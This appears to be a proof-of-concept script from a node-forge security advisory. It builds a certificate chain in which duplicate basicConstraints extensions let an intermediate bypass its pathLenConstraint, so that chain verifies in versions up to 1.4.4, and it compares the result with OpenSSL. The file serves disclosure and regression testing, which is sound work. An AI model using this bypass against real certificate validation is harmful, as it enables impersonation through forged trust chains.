// Security Advisory PoC
//
// https://github.com/digitalbazaar/forge/security/advisories/GHSA-4f2g-8g52-xpr2
//
// Yeaseen (@Yeaseen)
//
// Regression tests are in tests/unit/x509.js ("should reject certificates
// with duplicate extensions").
//
// Run: node tests/pocs/ghsa-4f2g-8g52-xpr2.js
//
// Output reported for <= 1.4.4:
//   control REJECTED: Certificate basicConstraints pathLenConstraint violated.
//   duplicate true
// Since 1.4.5 both chains are rejected; the duplicate chain with
// "Certificate has a duplicate extension." (bad_certificate).
//
// For comparison, OpenSSL rejects both chains (PEMs written to /tmp):
//   openssl verify -CAfile /tmp/forge-root.pem -untrusted /tmp/forge-bad.pem \
//     -untrusted /tmp/forge-sub.pem /tmp/forge-leaf.pem
//   openssl verify -CAfile /tmp/forge-root.pem -untrusted /tmp/forge-good.pem \
//     -untrusted /tmp/forge-sub.pem /tmp/forge-leaf.pem

'use strict'
const fs = require('node:fs')
const forge = require('../..')
const pki = forge.pki
const rootKey = pki.rsa.generateKeyPair(1024)
const intKey = pki.rsa.generateKeyPair(1024)
const subKey = pki.rsa.generateKeyPair(1024)
const leafKey = pki.rsa.generateKeyPair(1024)
const bc = (length) => ({name: 'basicConstraints', critical: true,
  cA: true, ...(length === undefined ? {} : {pathLenConstraint: length})})

function cert(serial, name, issuer, pub, signer, extensions) {
  const c = pki.createCertificate()
  c.serialNumber = serial
  c.publicKey = pub
  c.validity.notBefore = new Date('2025-01-01')
  c.validity.notAfter = new Date('2030-01-01')
  c.setSubject([{name: 'commonName', value: name}])
  c.setIssuer([{name: 'commonName', value: issuer}])
  c.setExtensions(extensions)
  c.sign(signer, forge.md.sha256.create())
  return pki.certificateFromPem(pki.certificateToPem(c))
}

const root = cert('01', 'Root', 'Root', rootKey.publicKey, rootKey.privateKey, [bc()])
const csr = pki.createCertificationRequest()
csr.publicKey = intKey.publicKey
csr.setSubject([{name: 'commonName', value: 'Intermediate'}])
csr.setAttributes([{name: 'extensionRequest', extensions: [bc()]}])
csr.sign(intKey.privateKey, forge.md.sha256.create())
const request = pki.certificationRequestFromPem(pki.certificationRequestToPem(csr))
if (!request.verify()) throw new Error('CSR signature failed')

// Issuer copies the CSR extension, then appends its pathLen=0 policy.
const copied = request.getAttribute({name: 'extensionRequest'}).extensions
const bad = cert('02', 'Intermediate', 'Root', request.publicKey,
  rootKey.privateKey, [...copied, bc(0)])
const good = cert('03', 'Intermediate', 'Root', request.publicKey,
  rootKey.privateKey, [bc(0)])
const sub = cert('04', 'Sub CA', 'Intermediate', subKey.publicKey,
  intKey.privateKey, [bc()])
const leaf = cert('05', 'Leaf', 'Sub CA', leafKey.publicKey,
  subKey.privateKey, [{name: 'basicConstraints', critical: true, cA: false}])
const store = pki.createCaStore([root])

for (const [label, intermediate] of [['control', good], ['duplicate', bad]]) {
  try {
    console.log(label, pki.verifyCertificateChain(store, [leaf, sub, intermediate]))
  } catch (e) {
    console.log(label, 'REJECTED:', e.message)
  }
}
for (const [name, c] of Object.entries({root, good, bad, sub, leaf})) {
  fs.writeFileSync(`/tmp/forge-${name}.pem`, pki.certificateToPem(c))
}
